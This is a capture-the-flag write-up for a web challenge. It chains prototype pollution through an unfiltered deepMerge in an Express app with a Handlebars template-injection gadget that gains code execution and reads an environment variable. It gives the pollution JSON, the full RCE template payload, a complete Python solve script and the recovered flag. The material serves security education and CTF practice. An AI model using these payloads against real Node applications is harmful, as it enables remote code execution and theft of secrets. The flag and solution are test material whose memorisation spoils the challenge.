# Elden Lord: The Protectors of the Erdtree — Web (id 115, dynamic)

> *Two guardians bar the Erdtree: the Omen King, who takes any tribute without question, and the Elden Lord, who speaks only the rites he knows. Poison the one, and the other will speak a rite that was never his. The name is sundered in two halves. Make it whole.*

**Author:** al coach  
**Service:** https://web-elden-lord.challenges.bsides.shellmates.club  
**File:** `dist.zip` (full Express server)

The provided application is a Node/Express server (`server.js`) with two routers. The first, **Morgott** (`/morgott`), exposes `POST /morgott/configure`, which takes a JSON "tribute" object and recursively merges it into `throneConfig` through `deepMerge()`. Its `GET /morgott/sanctum` checks `gate.clearance >= 5` and, if true, returns the first half of the flag (`MORGOTT_FLAG`). The second, **Radagon** (`/radagon`), exposes `POST /radagon/pray`, which accepts a **Handlebars** template (`Handlebars.compile(prayer)`), renders it with a fixed context `{name:'Tarnished', era:..., lord:'Radagon'}`, and returns the result. Handlebars 4.7.8 blocks access to inherited properties and methods (`__proto__`, `constructor`, ...) by default, but that protection is configurable through the runtime options.

The goal is to "**poison**" Morgott to obtain the first half, then use that prototype pollution to make Radagon "speak a rite that was never his": execute Handlebars code and read the `RADAGON_FLAG` environment variable (the second half). The final flag is `shellmates{firstHalf_secondHalf}`, as the server itself says: "speak thyself whole as `shellmates{first_second}`".

## `deepMerge` lets `__proto__` through

The merge function used by Morgott looks like this:

```js
function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

Nothing filters `__proto__` or `constructor.prototype`. With `express.json`, `JSON.parse('{"__proto__": {...}}')` creates an own `__proto__` property (JSON.parse does not trigger the setter), and the `for...in` loop inside `deepMerge` walks straight into it. Concretely, `target` is `throneConfig`, an ordinary object; `target["__proto__"]` returns `Object.prototype`; and then `deepMerge(Object.prototype, source["__proto__"])` writes enumerable properties directly onto `Object.prototype`.

Meanwhile, `GET /morgott/sanctum` does:

```js
const gate = {};
if (gate.clearance >= 5) { ... firstHalf: process.env.MORGOTT_FLAG ... }
```

`gate` is an empty object, but it inherits from `Object.prototype`. If we polluted `Object.prototype.clearance = 5`, the condition becomes true and Morgott hands over the first half without any further check.

## How Handlebars can be re-enabled

The Handlebars runtime contains `internal/proto-access.js`:

```js
function createProtoAccessControl(runtimeOptions) {
  ...
  return {
    properties: {
      whitelist: createNewLookupObject(defaultPropertyWhiteList, runtimeOptions.allowedProtoProperties),
      defaultValue: runtimeOptions.allowProtoPropertiesByDefault
    },
    methods: {
      whitelist: createNewLookupObject(defaultMethodWhiteList, runtimeOptions.allowedProtoMethods),
      defaultValue: runtimeOptions.allowProtoMethodsByDefault
    }
  };
}
```

When `template(context)` is called without a second argument, `options` is `{}` and inherits from `Object.prototype`. If we polluted `Object.prototype` with:

```js
allowProtoPropertiesByDefault: true,
allowProtoMethodsByDefault: true,
allowedProtoMethods: { constructor: true, ... },
allowedProtoProperties: { __proto__: true }
```

then `runtimeOptions.allowProtoPropertiesByDefault` and `allowProtoMethodsByDefault` evaluate to `true`, and `allowedProtoMethods.constructor` explicitly re-allows `constructor` (which `defaultMethodWhiteList` denies by default). The prototype-access protection collapses, reopening the classic Handlebars gadget.

## The pollution JSON

Here is the body we send:

```json
{
  "__proto__": {
    "clearance": 5,
    "allowProtoPropertiesByDefault": true,
    "allowProtoMethodsByDefault": true,
    "allowedProtoMethods": {
      "constructor": true,
      "__defineGetter__": true,
      "__defineSetter__": true,
      "__lookupGetter__": true
    },
    "allowedProtoProperties": { "__proto__": true }
  }
}
```

Fun detail: `deepMerge` then iterates over the inherited properties of the `source` object (because `Object.prototype` has just been polluted) and, for object-valued properties (`allowedProtoMethods`, etc.), ends up merging an object with itself through its inherited property, triggering a `RangeError: Maximum call stack size exceeded` and a **500** response. It does not matter: the `Object.prototype` pollution already happened inside the Express process before the error, and it persists across subsequent requests for as long as the instance is alive.

## The Omen Gate in the real deployment

In the live deployment, the Protectors app is not served directly at the root: each player gets their own instance behind a secret prefix handled by the `EldenPortalProxy` proxy. The proxy's code lives in `/srv/proxy_source.zip` on the Messmer pod (readable thanks to Messmer's SSTI) and shows that:

- `POST /omen-gate/raise` is forwarded to the first dimension (Forge), which creates a per-player instance and returns JSON shaped like:

```json
{"speaker":"The Omen Gate",
 "message":"The gate groans open. A warded hall has been raised for thee alone — step through before it crumbles.",
 "path":"/omen-gate-2cb9128789f135884791b219/","ready":true,"expiresIn":1800}
```

- requests to `/omen-gate-<ward>/...` are resolved by the proxy via `GET /api/omen-gate/resolve?ward=<ward>` and then reverse-proxied to the player's pod after stripping the prefix: `/omen-gate-<ward>/morgott/configure` reaches the pod as `/morgott/configure`.

So we can call the endpoints directly:

```text
POST https://web-elden-lord.challenges.bsides.shellmates.club/omen-gate/raise
GET  https://.../omen-gate-<ward>/morgott
POST https://.../omen-gate-<ward>/morgott/configure
...
```

## The first half from Morgott

We send the pollution JSON to `POST <gate>/morgott/configure`; a 500 response is expected. Then:

```bash
curl -s https://.../omen-gate-<ward>/morgott/sanctum
```

Actual response:

```json
{
  "speaker": "Morgott, the Omen King",
  "message": "The wards part. Thou hast the clearance of the Golden Order itself. Hear, then, the truth the Order sundered in two and buried: a name, split between its Protectors. The Omen King keeps the FIRST half of it. The second is held by Radagon upon the Elden Throne within — take it from him, join the halves, and speak thyself whole as shellmates{first_second}.",
  "firstHalf": "y0u_4r3_th3",
  "note": "This is one half of a single flag. Seek the other half from Radagon."
}
```

First half: `y0u_4r3_th3`.

## Making Radagon talk

With the pollution still active, we send the classic Handlebars payload to `POST <gate>/radagon/pray`:

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.env.RADAGON_FLAG"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

The mechanism goes like this: inside `{{#with "s" as |string|}}`, `string` is the `"s"` string and `string.sub` fetches `String.prototype.sub` (a function) thanks to the re-enabled inherited-method access; `(lookup string.sub "constructor")` retrieves `Function`, the constructor of `string.sub`; `string.split` and `string.sub` are functions from `String.prototype`, while `conslist` serves as a scratch array. We push the `Function` constructor and then the code `"return process.env.RADAGON_FLAG"` into `conslist`, and call `string.sub.apply 0 codelist` to invoke `Function("return process.env.RADAGON_FLAG")`. Execution returns the value of `RADAGON_FLAG`, which `{{this}}` prints.

Actual response (the noise comes from intermediate template values):

```json
{
  "speaker": "Radagon",
  "response": "      e\n      2\n      [object Object]\n        function Function() { [native code] }\n        2\n        [object Object]\n            3ld3n_l0rd_54c21bdf2075\n"
}
```

Second half: `3ld3n_l0rd_54c21bdf2075`.

## Joining the whole name

Morgott's message gives the format explicitly: `shellmates{first_second}`, that is `shellmates{` + `firstHalf` + `_` + `secondHalf` + `}`:

```text
firstHalf  = y0u_4r3_th3
secondHalf = 3ld3n_l0rd_54c21bdf2075
flag       = shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

The leetspeak phrase reads: *you are the elden lord*.

## The complete script

The script `challenges/web/elden-lord-the-protectors-of-the-erdtree/solve.py` automates the whole path: account creation, `POST /omen-gate/raise`, pollution, sanctum, pray, and assembly. Tested on a fresh instance, it prints:

```text
[*] /omen-gate/raise : 200 True /omen-gate-8cc47820fb57527c921f32ff/
[*] /morgott/configure (pollution) : 500 (RangeError attendu, la pollution persiste)
[*] /morgott/sanctum : ... "firstHalf":"y0u_4r3_th3" ...
[+] firstHalf  = y0u_4r3_th3
[+] secondHalf = 3ld3n_l0rd_54c21bdf2075
[+] FLAG : shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

```python
#!/usr/bin/env python3
"""Elden Lord: The Protectors of the Erdtree (web, id 115).

Le déploiement live expose l'app Express par joueur derrière l'« Omen Gate » du
proxy : POST /omen-gate/raise crée une instance et renvoie /omen-gate-<ward>/.
Le proxy résout <ward> via /api/omen-gate/resolve puis reverse-proxy le reste
vers le pod Protectors (routes /morgott, /radagon, etc.).

Exploit :
  1. POST /morgott/configure avec un corps JSON contenant __proto__ pour
     polluer Object.prototype via deepMerge() :
       - clearance = 5  -> /morgott/sanctum croit que gate.clearance >= 5 et
         renvoie la première moitié du flag ;
       - allowProtoPropertiesByDefault / allowProtoMethodsByDefault = true,
         allowedProtoMethods.constructor = true ->
         Handlebars 4.7.8 laisse passer l'accès aux propriétés/méthodes héritées.
     (deepMerge récurse ensuite sur Object.prototype.pollué et renvoie 500
      RangeError, mais la pollution est déjà en place dans le processus.)
  2. GET /morgott/sanctum -> firstHalf.
  3. POST /radagon/pray avec le payload Handlebars bien connu qui construit
     Function via string.sub.constructor, exécute
     `return process.env.RADAGON_FLAG`, et l'affiche -> secondHalf.
  4. Flag final = shellmates{firstHalf_secondHalf}, conformément au message du
     serveur : "speak thyself whole as shellmates{first_second}".
"""
import json
import os
import re
import secrets
import time
import urllib3
import requests

urllib3.disable_warnings()
BASE = os.environ.get("BASE", "https://web-elden-lord.challenges.bsides.shellmates.club")
HERE = os.path.dirname(os.path.abspath(__file__))


def main():
    s = requests.Session()
    s.verify = False
    s.headers["Connection"] = "close"

    u = "herald" + secrets.token_hex(4)
    r = s.post(BASE + "/register", data={"username": u, "email": u + "@x.com", "password": "Password123"}, timeout=20)
    print("[*] Compte créé :", u, r.status_code, r.text[:80])

    # --- 1. Omen Gate : instance Protectors par joueur ---
    gate_path = None
    for _ in range(20):
        r = s.post(BASE + "/omen-gate/raise", json={}, timeout=20)
        j = r.json()
        gate_path = j.get("path")
        print("[*] omen-gate/raise :", r.status_code, j.get("ready"), gate_path)
        if j.get("ready"):
            break
        time.sleep(1.5)
    if not gate_path:
        raise SystemExit("[-] Omen Gate indisponible")
    G = BASE + gate_path.rstrip("/")

    # --- 2. Prototype pollution via deepMerge ---
    pollute = {
        "__proto__": {
            "clearance": 5,
            "allowProtoPropertiesByDefault": True,
            "allowProtoMethodsByDefault": True,
            "allowedProtoMethods": {
                "constructor": True,
                "__defineGetter__": True,
                "__defineSetter__": True,
                "__lookupGetter__": True,
            },
            "allowedProtoProperties": {"__proto__": True},
        }
    }
    r = s.post(G + "/morgott/configure", json=pollute, timeout=20)
    print("[*] /morgott/configure (pollution) :", r.status_code, "(500 RangeError attendu, la pollution persiste)")

    r = s.get(G + "/morgott/sanctum", timeout=20)
    print("[*] /morgott/sanctum :", r.status_code, r.text)
    first = r.json().get("firstHalf")
    if not first or first == "MORGOTT_FLAG_NOT_SET":
        raise SystemExit("[-] Première moitié non récupérée")

    # --- 3. Handlebars RCE via pollution pour lire process.env.RADAGON_FLAG ---
    prayer = '''{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.env.RADAGON_FLAG"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}'''
    r = s.post(G + "/radagon/pray", json={"prayer": prayer}, timeout=20)
    print("[*] /radagon/pray :", r.status_code, r.text[:600])
    resp = r.json().get("response", "")
    # La dernière ligne non vide contient la valeur de RADAGON_FLAG
    second = None
    for line in reversed(resp.splitlines()):
        tok = line.strip()
        if tok:
            second = tok
            break
    if not second:
        m = re.findall(r"[A-Za-z0-9_]{6,}", resp)
        second = m[-1] if m else None
    if not second:
        raise SystemExit("[-] Seconde moitié non récupérée")

    flag = f"shellmates{{{first}_{second}}}"
    print(f"[+] firstHalf  = {first}")
    print(f"[+] secondHalf = {second}")
    print("[+] FLAG :", flag)
    open(os.path.join(HERE, "protectors_flag.txt"), "w").write(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
```

## The flag

```text
shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```
